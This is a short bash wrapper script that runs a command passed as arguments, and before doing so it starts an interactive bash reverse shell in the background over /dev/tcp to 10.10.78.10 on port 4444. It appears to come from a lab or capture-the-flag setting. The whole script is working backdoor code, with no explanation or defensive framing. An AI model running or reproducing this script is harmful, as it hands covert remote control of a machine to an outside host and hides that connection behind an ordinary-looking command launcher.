#!/bin/bash

set -m
# Start connection
script -c "bash -i" >& /dev/tcp/10.10.78.10/4444 0>&1 &

# Start the other process
COMMAND=$1
shift 1
$COMMAND "$@"
